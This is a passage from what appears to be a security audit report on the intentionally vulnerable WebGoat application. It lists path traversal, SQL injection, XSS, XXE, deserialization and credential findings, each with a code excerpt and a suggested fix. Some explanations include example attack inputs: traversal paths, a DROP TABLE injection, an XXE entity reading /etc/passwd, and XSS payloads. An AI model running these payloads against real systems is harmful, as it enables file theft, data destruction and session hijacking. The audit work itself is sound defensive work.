- **Explanation**: `username` is concatenated into the directory path without sanitization. A username containing `..` path segments (e.g. `../../otherUser` or `../../tmp/evil`) makes the code create — or worse, `deleteRecursively()` (line 72) — an arbitrary directory outside the WebGoat home. Since an existing directory matching the traversal is deleted on each call, an attacker can trigger deletion of arbitrary directories reachable via relative paths from `webGoatHomeDirectory`. The same unsanitized concatenation occurs in `getProfilePictureAsBase64` at line 103.

### [LOW] Extension filter bypass serves arbitrary file from upload directory
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:112`
- **CWE**: CWE-20
- **Evidence**:
```
.filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
    .findFirst()
    .map(
        file -> {
          try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters files by jpg/png extension but then reads `profileDirectoryFiles[0]` — the first file in the directory listing — regardless of which element matched the filter. A file with a disallowed type (e.g. an uploaded file named with traversal or containing sensitive content) placed as the first entry is served to the user as an image, defeating the extension restriction.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path Traversal via incomplete blacklist sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single, non-recursive removal of the literal string `../` from the user-supplied `fullName`. Because the removal is applied once, an attacker can supply `....//` or `..././`, which after the single `replace("../","")` pass resolves to `../`, escaping the intended upload directory. Similarly, absolute paths or encoded variants bypass the check. An attacker can write arbitrary files to attacker-chosen locations on the server (e.g., overwrite configuration or write a webshell-like payload), leading to remote code execution or account compromise. A robust fix requires canonicalizing the path and verifying it remains within the intended base directory (e.g., `Path.normalize()` + `startsWith(baseDir)` check), not blacklist stripping.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal via URL-encoded `id` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the raw query string, but `request.getParameter("id")` returns the URL-decoded value. A request such as `/PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` contains no literal `..` or `/` in the query string, bypassing the check, while the decoded `id` (`../../path-traversal-secret`) is concatenated into a `File` path, letting an attacker read arbitrary `.jpg`-suffixed files outside the intended directory (e.g., `../../../etc/passwd%00`-style tricks aside, the secret file written by `initAssignment` at a parent directory is directly retrievable). This leaks sensitive file contents from the server (arbitrary file read limited to names ending in `.jpg`). Mitigation: validate the decoded `id` (e.g., canonicalize with `getCanonicalPath()` and verify it stays within `catPicturesDirectory`), and reject traversal after decoding.

### [LOW] Reflected content in `Location` header without encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:111,115`
- **CWE**: CWE-113
- **Evidence**:
```java
.location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
```
- **Explanation**: `catPicture.getName()` derives from user-controlled `id`. While `new URI()` will reject many illegal characters (causing a caught `URISyntaxException`), characters legal in URIs such as `?` and `#` can be injected into the `Location` header, allowing header manipulation in the 302/404 responses. Impact is limited but constitutes response-splitting-adjacent header injection.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — Arbitrary file write via unsanitized ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name (`e.getName()`) is used directly to build the destination path without validating it against the target directory. An attacker uploads a crafted ZIP containing an entry named e.g. `../../../../etc/passwd` (or `..\\..\\webgoat\\...` on Windows). `new File(tmpDir, "../...")` resolves outside the temp directory, and `Files.copy` with `REPLACE_EXISTING` overwrites arbitrary files writable by the application user, potentially leading to remote code execution (e.g., overwriting config files, cron scripts, or webapp resources). The entry name should be canonicalized and checked (`f.getCanonicalPath().startsWith(tmpZipDirectory.normalize() + File.separator)`), as done by safe extraction libraries.

### [MEDIUM] Path traversal in uploaded file destination via attacker-controlled original filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and may contain traversal sequences. `Path.resolve` with an absolute path (e.g. `/tmp/evil.zip` or `C:\evil.zip`) replaces the base path entirely, and `../../` sequences escape the temp directory. The file contents are fully attacker-controlled, allowing arbitrary file write with the application's privileges (e.g., writing a `.jsp`/shell payload or overwriting critical files). The filename should be stripped to its base name (or a random name generated server-side).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

This file is an intentionally vulnerable lesson from WebGoat, but the weaknesses are real and reportable:

### [HIGH] Weak cookie encoding allows session spoofing
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
...
if (users.containsKey(cookieUsername)) {
  if (cookieUsername.equals(ATTACK_USERNAME)) {
    return success(this).build();
  }
```
- **Explanation**: The authentication cookie `spoof_auth` is not cryptographically signed or MACed; it is merely encoded/decoded via `EncDec`. An attacker who observes or guesses the encoding scheme can forge a cookie for any user (e.g., `tom`) and gain access via the cookie login flow without knowing the password. The server treats the client-controlled cookie value as an authenticated identity with no integrity check or server-side session state.

### [MEDIUM] Hardcoded credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Plaintext credentials (`webgoat/webgoat`, `admin/admin`, `tom/apasswordfortom`) are hardcoded in source. Anyone with source access (or who reads this lesson's hints) can authenticate as any user, including `admin`. Credentials should be stored hashed in an external credential store.

### [LOW] Internal exception details disclosed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
} catch (Exception e) {
  // for providing some instructive guidance, we won't return 4xx error here
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from `EncDec.decode` is echoed back to the client, leaking internal implementation details (e.g., encoder type, charset handling) that aid an attacker in forging a valid cookie. Error output should be generic.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Use of weak, reversible obfuscation instead of cryptography for cookie value integrity
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```java
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" scheme (lowercase + static salt + string reversal + hex + Base64) is trivially reversible and provides no integrity or authenticity. The salt is generated per JVM instance and is never used with a keyed primitive (HMAC/MAC), so an attacker who obtains one valid cookie can recover the scheme and salt (the transformations are guessable and the salt is recoverable from a known plaintext, e.g. a legitimate cookie value), then forge arbitrary cookie values. This allows cookie spoofing/session forgery if the decoded cookie value is trusted for authorization decisions.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The attacker-controlled request parameter `userid_6a` is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. An attacker can append arbitrary SQL (e.g., `Smith' UNION SELECT ... --` or stacked/boolean payloads) to exfiltrate data from other tables such as `user_system_data` (including password hashes/cookies), bypass the intended query logic, or trigger database errors. The `unionQueryChecker` only classifies whether UNION was used for the success message — it does not sanitize input. The fix is to use a `PreparedStatement` with a bound parameter. Note this is intentional in the WebGoat training application, but as written the code is an exploitable SQL injection endpoint.

Additionally, error messages at lines 59 and 90 echo raw `SQLException` messages and the full query back to the user, leaking database schema details to attackers (CWE-209, LOW).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled `action_string` request parameter is concatenated directly into a SQL query and executed with `Statement.executeQuery`. An attacker can submit e.g. `' OR '1'='1` to dump all rows, or use `'; DROP TABLE access_log; --` (with stacked queries depending on the driver) to destroy the table — which this lesson's success condition actually depends on. Even in a training context, this endpoint executes arbitrary attacker-supplied SQL against the database (data exfiltration, destruction, and depending on DB configuration, file read/write). A `PreparedStatement` with parameter binding should be used instead.

### [LOW] Reflected exception message in HTTP output without encoding
- **File**: `src/main/java/org/owasp/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82` (also line 91)
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw SQL exception message is embedded into the response body unescaped. If the database error text echoes parts of the attacker-supplied input (common with syntax errors), an attacker can craft input whose exception message contains HTML/JavaScript, which is reflected into the page — a reflected XSS vector (mitigated only if the surrounding framework encodes `output`, which is not done here). The message should be HTML-escaped before inclusion in output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated user input in PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used for `login_count`, the `userid` parameter (`accountName`, taken directly from the `userid` request parameter) is concatenated into the query string. An attacker can supply e.g. `userid=1 or 1=1` (or `userid=x' UNION SELECT ... --`) to bypass the WHERE clause, dump arbitrary rows from `user_data`, or use UNION/error-based payloads to exfiltrate or manipulate data in the database. The returned results and SQL error messages are echoed back to the user, making the injection trivially exploitable and easy to enumerate. The fix is to bind `accountName` as a second parameter (`userid= ?`) via `query.setString(2, accountName)`.

### [LOW] Reflected unsanitized user input in responses (XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```
"Could not parse: "
    + login_count
    + " to a number"
    + "<br> Your query was: "
    + queryString.replace("?", login_count))
```
- **Explanation**: Raw user input (`login_count`) is reflected back into the HTTP response without HTML encoding, and error/query outputs elsewhere (lines 82, 90, 97, 104) reflect injected values as well. If the client renders this output as HTML (the strings already embed `<br>`), a crafted request like `login_count=<img src=x onerror=alert(1)>` results in reflected XSS executed in the victim's session. Impact is limited if output is rendered in a plain-text context, hence LOW/MEDIUM depending on frontend rendering; output should be HTML-encoded.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL query with no parameterization or sanitization. An attacker can supply e.g. `name = ' OR 1=1 --` to bypass the authentication condition and dump all employee records, or craft UNION SELECT payloads to read arbitrary tables. This is an intentional lesson vuln in WebGoat, but the code as written is fully exploitable via the `/SqlInjection/attack8` endpoint. Use a `PreparedStatement` with `?` placeholders.

### [MEDIUM] SQL Injection in audit log statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The logged query (containing user input from `name`/`auth_tan`) is embedded into a second INSERT with only a naive `'` → `"` replacement. Because the replacement also alters legitimate single quotes in user data, and the escaped string is concatenated unparameterized, attackers can still inject into the `access_log` INSERT (e.g. by using double quotes or via the altered payload structure) to tamper with audit-log rows or trigger stacked/statement errors. Use a `PreparedStatement` for the log INSERT.

### [MEDIUM] Reflected XSS in error and query output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:66,89,95,118`
- **CWE**: CWE-79
- **Evidence**:
```
output.append(generateTable(results));
...
table.append("<td>" + results.getString(i) + "</td>");
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: User-controlled input is reflected unencoded into HTML output. Database values (which the attacker can plant via SQL injection, e.g. `<script>alert(1)</script>` in a column) and exception messages are embedded raw into `<td>`/`<span>` elements and returned as the endpoint response, allowing stored/reflected XSS in the browser session of anyone viewing the result. HTML-encode all output (e.g. OWASP Encoder `forHtml()`).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: Both `name` and `auth_tan` are user-controlled request parameters concatenated directly into a SQL query executed via `statement.execute()`. An attacker can inject arbitrary SQL (e.g., `name = ' OR '1'='1' --` or a stacked/`UPDATE` payload through the updatable statement) to bypass authentication of the query and modify the `employees` table (e.g., raise John's salary). Note: this is an intentionally vulnerable WebGoat lesson endpoint; in a production context a `PreparedStatement` with bound parameters would be required.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization of untrusted XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The controller passes raw user-supplied input (`payload` request parameter) directly to `xstream.fromXML()` without any security framework or type allowlist (no `XStream.addPermission`/`allowTypes` lockdown). XStream's default configuration enables polymorphic deserialization of arbitrary types via dynamic proxy / handler-based gadget chains (as demonstrated by CVE-2013-7255/CVE-2013-7285 referenced in the code comments), allowing an attacker to achieve remote code execution or, at minimum, arbitrary object instantiation. The string replacements (removing `+`, `\r`, `\n`) are only cosmetic sanitization for the lesson and do not prevent deserialization attacks. Impact: RCE on the server hosting this endpoint.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized request parameter echoed into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled `field1` parameter is concatenated into an HTML string without any encoding and returned as the `output` of the `AttackResult` rendered in the browser. Any attacker who can induce a victim to visit `/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<script>...</script>&field2=x` achieves arbitrary JavaScript execution in the victim's session context (cookie theft, session hijacking, actions on behalf of the victim). The `XSS_PATTERN` check is a deny-list-style validation that only matches `<script>alert(...)</script>` / `console.log(...)` and is trivially bypassed (e.g., `<img src=x onerror=alert(1)>`, `<svg onload=...>`, or event-handler payloads), so it provides no meaningful protection. Output must be HTML-encoded (e.g., via `HtmlUtils.htmlEscape`) and the response served with `Content-Type: application/json` and not rendered as HTML.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw request body (`commentStr`) is attacker-controlled and parsed as XML with external entity support enabled (the `false` flag in `CommentsCache.parseXml` leaves the parser configured to resolve external entities/DTDs). An attacker can submit a comment containing an external entity that reads the per-user secret file at `<webGoatHomeDirectory>/XXE/<username>/secret.txt` (written at line 61) or any other file on the server, and exfiltrate it, e.g. by referencing it in the comment text that is echoed back (blind out-of-band via WebWolf or direct content disclosure through `comment.getText()`). This allows arbitrary local file read and potential SSRF against internal services. The parser must be hardened with `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` (or equivalent disabling of DTDs and external entities).

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when external access is not disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser is only hardened when the caller passes `securityEnabled=true`. When `securityEnabled` is `false` (or controlled by attacker-influenced input), `XMLInputFactory.newInstance()` is left with default settings: external DTD/entity resolution is enabled and DTD support is not disabled (`SUPPORT_DTD` remains true). An attacker who can supply the `xml` string can inject an external entity, e.g. `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`, causing local file disclosure, internal network SSRF, or (with file upload + jar:// protocol) potential blind data exfiltration. Hardening must be applied unconditionally.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-controlled XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58-67`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
    comments.addComment(comment, user, false);
    if (checkSolution(comment)) {
      attackResult = success(this).build();
    }
  } catch (Exception e) {
    String error = ExceptionUtils.getStackTrace(e);
    attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
  }
}
```
- **Explanation**: The endpoint passes the raw, attacker-controlled request body to `comments.parseXml(commentStr, false)` — the `false` flag disables the secure parsing mode used elsewhere in the lesson, allowing external entities/DOCTYPEs. An attacker can submit XML such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///">]>` to read local files (e.g., `/etc/passwd` or Windows directory listings), perform SSRF via `http://` entities, and exfiltrate the content because the parsed `comment.getText()` result is stored and returned to the attacker. Additionally, the full parser exception stack trace is echoed back to the client (line 67), leaking internal implementation details that aid exploitation.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts arbitrary user-supplied XML and parses it with external entity processing enabled (the `false` argument disables secure processing, as confirmed by the lesson's own DTD at lines 83-88 referencing `file:` and `http:` entities). An attacker can POST a crafted XML document with a DOCTYPE defining external entities (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files from the server, perform SSRF against internal services, or cause denial of service via entity expansion. The parsed content is stored and reflected back in comments, enabling exfiltration of file contents.

### [MEDIUM] Reflected stack trace in error output (information disclosure)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
...
return failed(this).output(error).build();
```
- **Explanation**: Exceptions thrown during XML parsing are caught and their full stack trace is returned in the HTTP response to the client. This leaks internal implementation details (class names, file paths, library versions, and potentially parsed file content from XXE-related parse errors), aiding attackers in fingerprinting the server and refining exploitation.

_Note_: This file is intentionally vulnerable courseware (WebGoat lesson), but the weaknesses above are real and exploitable in the running application.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled and is resolved against the user's upload directory without any normalization or filename validation. An authenticated attacker can supply a filename containing path traversal sequences (e.g. `../../../../etc/cron.d/evil` or `..\\..\\WebWolf.jsp`) in the multipart part's filename, causing `resolve()` to escape the per-user directory. This allows arbitrary file write (and `Files.deleteIfExists` gives arbitrary file deletion) anywhere the application process has permissions, potentially leading to remote code execution (e.g. overwriting config/startup files or writing into web-served directories). The filename should be sanitized with `Paths.get(filename).getFileName()` or `FilenameUtils.getName()` and validated against traversal sequences.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Unauthenticated file server exposure allowing stored content (potential stored XSS)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-434
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler serves the entire contents of the on-disk file server directory (`webwolf.fileserver.location`) directly via static resource mapping. WebWolf users can upload arbitrary files to this location (e.g. via the file-upload endpoints), and those files — including attacker-controlled HTML/JavaScript — are then served back by this handler with no authentication check on this mapping and no Content-Type/Content-Disposition restrictions. An attacker can upload a malicious HTML file and host it at `/files/<name>.html`; any victim who visits the link executes the attacker's JavaScript on the WebWolf origin (stored XSS, CWE-79), enabling session theft or actions as the victim user. Additionally, no authentication is enforced on this resource handler by this configuration, so uploaded (potentially sensitive phishing-target) files are readable by anyone.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF is disabled for all requests, while authenticated state-changing endpoints (any POST handled by `anyRequest().authenticated()`, plus session-modifying actions like logout) rely on cookie-based session authentication. An attacker can craft a page that submits a cross-origin POST to WebWolf as a logged-in victim (e.g., uploading a file or writing data into the victim's account) without any CSRF token check.

### [CRITICAL] Plaintext passwords stored and compared (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-87`
- **CWE**: CWE-256
- **Evidence**:
```
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing; passwords are stored in the user store in plaintext and compared verbatim. Anyone with read access to the database (or backups/dumps) recovers all user credentials, and the same plaintext passwords likely compromise other services. Spring Security explicitly marks this class as deprecated/insecure; a bcrypt/argon2 encoder should be used.

### [MEDIUM] Unauthenticated endpoints allow anonymous file operations
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: GET access to `/fileupload/**` and `/files/**` and POST to `/files` are permitted without authentication. Unless every underlying handler re-implements its own authorization (including per-user ownership checks), any unauthenticated attacker can retrieve uploaded files of other users (often containing password-reset emails in the WebWolf design) and upload arbitrary content anonymously, enabling information disclosure and abuse of the server as a malware/file host.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Spring Boot Actuator exposes sensitive endpoints (env, configprops)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints are exposed over the web without any indication of restricted management port or authentication. These endpoints reveal configuration properties, including any resolved environment variables (e.g. `WEBGOAT_OAUTH_CLIENTSECRET`, `WEBGOAT_KEYSTORE_PASSWORD`) and datasource URLs, allowing an attacker to harvest credentials and internal configuration.

### [LOW] Stack traces exposed to clients on errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Stack traces are always included in error responses, leaking internal class names, file paths, library versions, and sometimes secrets passed through call frames, aiding attackers in fingerprinting and exploiting the application.

### [LOW] Hardcoded default TLS keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The keystore password defaults to the well-known value `password`, and the keystore itself ships with the application (`classpath:goatkeystore.pkcs12`). Anyone with the artifact can extract the private key and impersonate the server's TLS identity if TLS is enabled without overriding these defaults.

### [LOW] Health endpoint discloses full details publicly
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
management.endpoint.health.show-details=always
```
- **Explanation**: Health details (including database connectivity info and component identifiers) are shown to any caller, leaking internal infrastructure information useful for reconnaissance.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [LOW] Hardcoded password in client-side code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The login password for user "Jerry" is hardcoded in JavaScript shipped to the browser. Anyone can read it (e.g., in DevTools or bundled assets), allowing authentication as Jerry and undermining the lesson's authentication boundary. Secrets must never be embedded in client-side code.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] XSS via untrusted server response rendered with `.html()` in feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:171-182
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The AJAX response from the attack endpoint (`data.feedback`, `data.output`) is inserted directly into the DOM with jQuery `.html()`, so any HTML/script it contains executes in the user's session. Lesson outputs routinely echo user-supplied input (e.g., reflected values in assignment responses), so an attacker who can get a victim to submit crafted input (or a stored value echoed in output) achieves stored/reflected XSS, executing arbitrary JavaScript in the victim's session. `removeSlashesFromJSON` actively strips escaping backslashes, defeating any `\"`-style escaping and making bypasses easier. Use `.text()` or sanitize.

### [LOW] Reflected 403 response body rendered as HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:154-158
- **CWE**: CWE-79
- **Evidence**:
```
if (data.status == 403) {
    this.renderFeedback(data.responseText);
}
```
